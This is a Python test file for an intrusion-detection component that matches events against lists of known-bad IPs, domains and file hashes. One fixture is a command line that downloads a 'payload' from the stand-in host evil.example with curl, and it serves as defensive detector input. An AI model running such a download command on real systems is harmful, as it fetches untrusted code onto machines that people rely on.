"""L1 IOC detector tests: IPs, domains, executable hashes."""

from __future__ import annotations

from pathlib import Path

from agent.schema import new_event
from backend.detection.ioc import IOCDetector
from backend.enrichment.processes import EnrichedEvent


def _ioc_dir(tmp_path: Path) -> Path:
    d = tmp_path / "ioc"
    d.mkdir()
    (d / "ips.txt").write_text("# comment\n203.0.113.66\n", encoding="utf-8")
    (d / "domains.txt").write_text("evil.example\n# bad2.example\n", encoding="utf-8")
    (d / "sha256.txt").write_text("a" * 64 + "\n", encoding="utf-8")
    return d


def _process_event(*, cmdline: str, sha256: str | None = None, pid: int = 10):
    return new_event(
        "host-a",
        "process_exec",
        ts="2026-12-14T15:00:00.000Z",
        source="psutil",
        process={
            "pid": pid,
            "ppid": 1,
            "start_time": 100.0,
            "exe": "/bin/sh",
            "cmdline": cmdline,
            "exe_sha256": sha256,
        },
    )


def _net_event(dst_ip: str, pid: int = 10):
    return new_event(
        "host-a",
        "net_connect",
        ts="2026-12-14T15:00:01.000Z",
        source="psutil",
        net={
            "pid": pid,
            "process_start_time": 100.0,
            "src_ip": "10.0.0.2",
            "src_port": 50000,
            "dst_ip": dst_ip,
            "dst_port": 443,
            "proto": "tcp",
            "direction": "outbound",
        },
    )


def test_ioc_matches_ip_domain_and_hash(tmp_path: Path) -> None:
    detector = IOCDetector(_ioc_dir(tmp_path))

    net = _net_event("203.0.113.66")
    ip_signals = detector.evaluate(EnrichedEvent(event=net))
    assert len(ip_signals) == 1
    sig = ip_signals[0]
    assert (sig.layer, sig.rule_id, sig.score) == ("ioc", "IOC-IP", 0.95)
    assert sig.evidence_event_ids == [net.event_id]
    assert sig.technique_id and "known-bad IP" in sig.reason

    domain_event = _process_event(cmdline="curl http://evil.example/payload -o /tmp/x")
    domain_signals = detector.evaluate(EnrichedEvent(event=domain_event))
    assert len(domain_signals) == 1
    assert domain_signals[0].rule_id == "IOC-DOMAIN"
    assert "evil.example" in domain_signals[0].reason

    hash_event = _process_event(cmdline="/tmp/x", sha256="a" * 64)
    hash_signals = detector.evaluate(EnrichedEvent(event=hash_event))
    assert len(hash_signals) == 1
    assert hash_signals[0].rule_id == "IOC-SHA256"
    assert hash_signals[0].technique_id == "T1204.002"


def test_ioc_domain_boundary_and_no_false_positives(tmp_path: Path) -> None:
    detector = IOCDetector(_ioc_dir(tmp_path))

    fake_domain = _process_event(cmdline="curl http://notevil.example/payload")
    assert detector.evaluate(EnrichedEvent(event=fake_domain)) == []

    benign_ip = _net_event("93.184.216.34")
    assert detector.evaluate(EnrichedEvent(event=benign_ip)) == []

    unknown_hash = _process_event(cmdline="ls", sha256="b" * 64)
    assert detector.evaluate(EnrichedEvent(event=unknown_hash)) == []


def test_ioc_uses_enriched_process_hash_for_net_event(tmp_path: Path) -> None:
    from agent.schema import make_process_key
    from backend.enrichment.processes import EnrichedEvent, enrich_event

    detector = IOCDetector(_ioc_dir(tmp_path))
    proc = _process_event(cmdline="/tmp/loader", sha256="a" * 64, pid=77)
    net = _net_event("93.184.216.34", pid=77)
    enriched_proc = EnrichedEvent(
        event=proc,
        process={
            "process_key": make_process_key("host-a", 77, 100.0),
            "host": "host-a",
            "pid": 77,
            "exe": "/bin/sh",
            "cmdline": "/tmp/loader",
            "exe_sha256": "a" * 64,
        },
        lineage="sh(77)",
        parent_known=False,
        depth=0,
    )
    assert detector.evaluate(enriched_proc)

    # An enriched net event whose resolved process carries the bad hash fires too.
    net_enriched = EnrichedEvent(event=net, process=enriched_proc.process, lineage="sh(77)")
    signals = detector.evaluate(net_enriched)
    assert [s.rule_id for s in signals] == ["IOC-SHA256"]
